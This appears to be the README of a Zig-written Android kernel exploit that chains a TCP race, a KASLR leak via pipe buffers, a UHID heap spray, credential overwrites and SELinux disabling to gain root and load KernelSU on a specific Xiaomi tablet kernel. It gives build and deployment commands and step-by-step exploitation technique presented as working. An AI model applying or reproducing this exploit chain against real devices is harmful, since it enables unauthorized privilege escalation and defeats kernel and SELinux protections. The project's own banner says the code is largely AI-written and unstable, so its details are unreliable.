> [!CAUTION]
>  ⚠️ **Experimental project statement**: This project is still in the experimental research stage, with limited operational stability. The probability of kernel panic is significantly higher than the two vulnerabilities CVE-2026-98260 and CVE-2026-99491. It is recommended to prioritize the above items for daily use. Welcome to submit PR and various optimization suggestions.
>  ⚠️ **AI Statement**: This project is essentially entirely written by AI and there may be any potential issues that may arise

# o3-143204-pe — CVE-2026-143204 privilege escalation (Zig 0.17.1)

Single-process, no-libc, static aarch64 port of the `XRING-CVE-2026-143204`
chain targeting `6.18.21-android17-5-gc3cd730ba182-abogki587179908-4k`
(Xiaomi Pad 9 ProMax)

Device-verified: full chain reaches `QUARANTINE success=1 reason=root`,
KernelSU live and `su -c id` → `uid=0 context=u:r:ksu:s0`.

## Usage

Build (requires Zig 0.17.1):

```bash
zig build test              # host unit tests
zig build -Drelease=true    # zig-out/bin/o3pe
```

Run on device (no arguments = full chain with tuned defaults):

```bash
adb push prebuilt/o3pe /data/local/tmp/o3pe
adb push assets/ksu.ko /data/local/tmp/ksu.ko
adb shell "chmod 755 /data/local/tmp/o3pe && cd /data/local/tmp && ./o3pe"
```

The credential-capture fork keeps the parent parked in `wait4` while the
child is the long-lived worker, so `adb shell` (and any log pipe/`tee`) stays
attached for the whole run.  A leak-stage `[race] gate miss ...` line is a
normal single-attempt miss: the retry prints `[*] leak stage 1 ...` with the
next delay instead of the command exiting with `code=0` and truncating the
log.  The leak delay sweep tries shorter delays first (`20,18,16,14` us) then
longer ones (`22,24,26,28` us), because an `inflight=false` miss means the old
peer finished before Q sampled and needs an earlier morph/Q start.

Optional single argument stops after a phase for bring-up:

```bash
./o3pe leak | enforce | cap
./o3pe help
```

Swap the LKM without rebuilding: put a 9romax-compatible KernelSU or
derivative `.ko` built for this KMI at `/data/local/tmp/ksu.ko`.  The loader
resolves every undefined symbol of that particular module by name against a
compact kernel symbol table (`src/kallsyms.bin`: ~9,526 symbols / ~114 KB)
that contains all exported target-kernel symbols (`__ksymtab_*`), the exact
469-symbol table used by the 9romax target (exp61821s gc3cd730ba182, including
KernelSU's non-exported internals), all 247 imports of the currently used
9romax LKM, and the 7spro reference KernelSU variant imports.  It rebinds
each symbol to `link_addr + slide` (`SHN_ABS`).  This avoids embedding the
full 139,832-symbol ~1.7 MB map.  For a module importing other non-exported
symbols regenerate the table without rebuilding code:
`python3 tools/gen_kallsyms.py --ko /path/ksu.ko` (or `--no-exports` to shrink
to the allow-list only, `--all` for every kernel symbol).  An unsupported
strong import fails with `KSU_SYMS missing=... first=...`.

The module currently used on the target is
`android17-6.18-kg5_kernelsu.ko` (510,672 bytes, sha256
`7d40113e8b0da3807d2c7530c64b77b3ea7d0ab8db460c65fbf35edbf59fa94b`), with
247 strong imports and 0 weak.  Check any module in advance with:

```bash
python3 tools/verify_ko.py /path/to/ksu.ko
# strong undefined: 247  resolved: 247  missing: 0
```

The `6.18.32-4k-...` vermagic release prefix of that module differs from the
target `6.18.21-android17-5-...` release, but this is not a blocker: the
module has an empty `__versions` section and the target enables
`CONFIG_MODVERSIONS`, so the kernel compares only the
` SMP preempt mod_unload modversions aarch64` suffix, warns once per missing
CRC and continues; the loader rebinds all imports to `SHN_ABS` before
`finit_module`.  Expected success: `KSU_INPROC_FINIT ok bound=247 missing=0
size=510672` and `ROOT_PROOF ... kernelsu_live=true`.

Kernel symbol addresses are not hand-edited: they are generated into
`src/kernel_addrs.zig` from `kernel/syms.txt` + `tools/kernel_addrs.txt`
(see "Kernel upgrade" below).


## Code conventions

- Fallible syscall/library calls return Zig error unions (`SysError!T`,
  `error{...}!T`); callers use `try` / `catch` / `if (...) |v| ... else |err|`.
  No negative-errno sentinel returns or `errno()` unpacking.
- Absent values are optionals (`?T`: `traceLastU64`, `readModuleBlacklistPtr`,
  `capEff`, `validateSlide`, `FakeParams`, …).
- `src/errno.zig` maps Linux errno values to named Zig errors once at the
  raw syscall layer (`sys.zig` / `xr_sys.zig`); upper layers only handle
  named errors.  `src/xr_root.zig`, `xr_net.zig`, `xr_leak.zig` use
  `errdefer` for fd cleanup and return values (`Endpoint`, `MemInfo`,
  `Run`) instead of C-style out-parameters.

## Layout

```
src/
  xring.zig       entry, CLI, phases, quarantine
  errno.zig       errno <-> Zig error mapping
  sys.zig         raw filesystem/process syscalls (SysError!T)
  xr_sys.zig      raw socket/thread/futex/clock syscalls (SysError!T)
  kernel_addrs.zig  AUTO-GENERATED kernel symbol addresses (from kernel/syms.txt)
  xr_profile.zig  re-exports the generated symbol addresses
  xr_net.zig      4082-insn cBPF filter, socket builders, connect/accept loops
  xr_race.zig     role-switch race + TCP_INFO gate
  xr_leak.zig     pipe_buffer reclaim -> KASLR slide
  xr_root.zig     guard sockets + UHID spray + write primitives
  ksu.zig         generic LKM symbol rebinding + finit_module
  kallsyms.zig    compact FNV-1a lookup over the target symbol table
  kallsyms.bin    ~9,526-symbol map (~114 KB; exports + 469 9romax + LKM imports + variants)
  ksu_ko_imports.zig  247 strong imports of the current 9romax LKM (test fixture)
  log.zig         fsync-per-line logging
  xr_test.zig / ksu_test.zig   host unit tests
build.zig         build script (artifact zig-out/bin/o3pe)
tools/
  gen_kernel_addrs.py  generates src/kernel_addrs.zig (symbol addresses)
  kernel_addrs.txt     manifest: Zig constant <TAB> kernel symbol <TAB> doc
  gen_kallsyms.py      builds src/kallsyms.bin from kernel/syms.txt + tools/ksu_syms.txt
  ksu_syms.txt         allow-list of symbols imported by supported KSU variants
  verify_ko.py         checks an LKM against src/kallsyms.bin (missing count)
```

## Kernel upgrade

All kernel-image symbol addresses the chain uses live in the generated
`src/kernel_addrs.zig`.  After replacing the target kernel dump:

```bash
# 1. replace kernel/syms.txt with the new System.map / kallsyms dump
#    (replace kernel/btf.txt and kernel/kconfig too for offset review)
python3 tools/gen_kernel_addrs.py         # regenerate src/kernel_addrs.zig
python3 tools/gen_kallsyms.py             # regenerate src/kallsyms.bin (base follows _text)
python3 tools/gen_kernel_addrs.py --check # optional: fail if addresses are stale
zig build test && zig build -Drelease=true
```

- `tools/kernel_addrs.txt` maps each Zig constant to a kernel symbol and doc
  comment.  If a new symbol is needed, add a row there and rerun the script;
  missing or ambiguous symbols abort generation instead of emitting zero.
- The link base is derived from `_text` (must be 2 MiB aligned), and
  `gen_kallsyms.py` now derives the same base from `syms.txt`, so a kernel
  rebuilt at a different base works without editing Python code.
- `gen_kernel_addrs.py --check` exits non-zero if `src/kernel_addrs.zig` is
  stale; the host tests also cross-check the generated constants against the
  embedded `kallsyms.bin` table.
- Structure offsets / heap geometry (e.g. `cred` offsets, `sk_buff` layout)
  remain in the source files; re-verify them against the new BTF before
  trusting a new kernel build.

## Chain

1. **Trace**: install only `sbr` / `pcr` / `pco` kprobes (`sbr` prepares the
   fake skb layout, `pcr` leaks this process's `cred`, `pco` reads
   `__per_cpu_offset[cpu]`). Fork once to read the child's `cred`; tracing is
   stopped during the leak phase and cleared + re-armed before each final race.
2. **Leak** (≤ 8 stages): IPv6 TCP listener role-switch race
   (`connect(AF_UNSPEC)`) leaves `ooo_last_skb` dangling; 384 × 128 KiB pipes
   reclaim the slot, and leaked `pipe_buffer[2].ops` gives
   `slide = ops - anon_pipe_buf_ops` (must be 2 MiB aligned).
3. **Final stages** (≤ 8 per phase; 1648 guard sockets, 4928 × 512 B UHID
   fake-skb spray):
   - `mb` (only if `module_blacklist=` on cmdline): `sock_rfree` decrements
     the `module_blacklist` pointer value by `0x6b`.
   - `cap`: `sock_rfree` with `per_cpu_fw_alloc = cred + 0x40 - pcoff`,
     `truesize=0x1000` → `cap_effective = 0x1ffffffffff`.
   - `enforce`: `__sock_wfree` at `selinux_state - 0x17c`, `truesize=1`
     → `/sys/fs/selinux/enforce == 0`.  Runs **last**, immediately before the
     LKM load (skipped if KernelSU is already live) to keep the globally
     permissive window as short as possible.
4. **LKM**: `.symtab` undefined symbols of `/data/local/tmp/ksu.ko` are looked
   up in `kallsyms.bin` and rebound to `SHN_ABS` (`addr + slide`) → memfd →
   `finit_module`; `EEXIST` counts as success (already live).  Works with any
   LKM whose imported symbols exist in the target kernel.  Right after the
   load attempt (success, `EEXIST`, or failure) `/sys/fs/selinux/enforce` is
   restored/verified as `1` (KernelSU's init does this on success; the tool
   also writes it via selinuxfs and logs `SELINUX_RESTORED`), so the device is
   never left globally permissive.

## Failure semantics (important)

- Once any attempt has morphed a listener (`hazard_retained`), the process owns
  descriptors referencing potentially freed kernel objects. Any fatal error
  enters **QUARANTINE**: pause forever, keep every fd open, set
  `oom_score_adj=-1000`, remove the tracefs kprobes and stop tracing, then
  park in an untimed futex wait (no periodic wakeups). **Never kill a
  quarantined process** (closing its fds can double-free and panic); reboot to
  reset.
- Fatal signals (`HUP/INT/QUIT/TERM/PIPE/USR1/USR2/ALRM`) are ignored from
  startup.
- Pre-morph setup misses clean up and allow the next stage.  A post-morph
  gate miss keeps the victim/Q descriptors open (never closes them) and
  advances to the next stage; batches are capped at 8 stages, then quarantine.
  An exhausted leak phase with `hazard_retained` quarantines (`success=0`).
- Rebooting a boot that still holds hazard fds may itself panic on shutdown
  (`boot_reason=kernel_panic,...`); reboot again to continue.
- Logging fsyncs every line and the `/data/local/tmp` directory at startup so
  the log survives an f2fs rollback after a panic.
- `mb` branch is unit-tested but not exercised on device (no
  `module_blacklist=` on the test device).

## Reference

- Upstream: <https://github.com/ChaYeWuu/XRING-CVE-2026-143204>

## Machine-readable events

Both builds print a small append-only event protocol on their log stream that a launcher app
can parse. Each event is a single line starting with `O3PE_EVT v=1 ` followed by
space-separated `key=value` fields (`reason=` is always last and takes the rest of the line):

```
O3PE_EVT v=1 kind=start profile=143204|143466 [mode=full|check]
O3PE_EVT v=1 kind=phase name=<phase> [slide=<hex>]
O3PE_EVT v=1 kind=result status=ok|fail reason=<text>
O3PE_EVT v=1 kind=exit code=<n>
```

`kind=result` is the terminal verdict; the worker stays resident by design after it arrives,
so consumers must not wait for process exit. `kind=exit` is emitted only on clean early exits.
143466 logs to stderr; 143204 logs to stdout; merge both streams.
